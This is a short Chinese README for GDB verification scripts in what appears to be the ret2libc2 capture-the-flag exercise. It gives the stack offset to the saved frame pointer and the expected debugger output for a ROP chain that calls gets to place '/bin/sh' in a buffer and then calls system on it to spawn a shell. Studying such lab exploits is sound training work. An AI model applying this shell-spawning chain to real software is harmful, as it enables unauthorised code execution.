# ret2libc2 GDB 验证脚本

在 `cases/ret2libc2` 目录下运行，并先按 `analysis.md` 获取
`target/ret2libc2`、激活项目虚拟环境。

## 1. 生成输入

```bash
python debug/make_inputs.py
```

## 2. 查看偏移

```bash
gdb -q ./target/ret2libc2 -batch -x debug/check_stack.gdb
```

应输出 `ebp - s = 0x6c`。

## 3. 查看 ROP 链

```bash
gdb -q ./target/ret2libc2 -batch -x debug/check_flow.gdb
```

两次 `gets` 在同一进程、同一 stdin FILE 中，第二行即使被第一次
`gets` 预读也会留在该 FILE 缓冲区，供第二次 `gets` 读取；因此直接
使用包含两行的 `/tmp/ret2libc2_flow.bin`。
在 `main` 的 `ret`、`gets@plt` 和 `system@plt` 处断下，应看到：

```text
before ret: ... 栈上依次是 gets@plt, pop ebx;ret, buf2, system@plt, ...
at gets@plt: [esp]=0x804843d [esp+4]=0x804a080
at system@plt: [esp]=0xdeadbeef [esp+4]=0x804a080
0x804a080: "/bin/sh"
```

即 ROP 链先调用 `gets(buf2)` 写入 `/bin/sh`，再调用 `system(buf2)`。
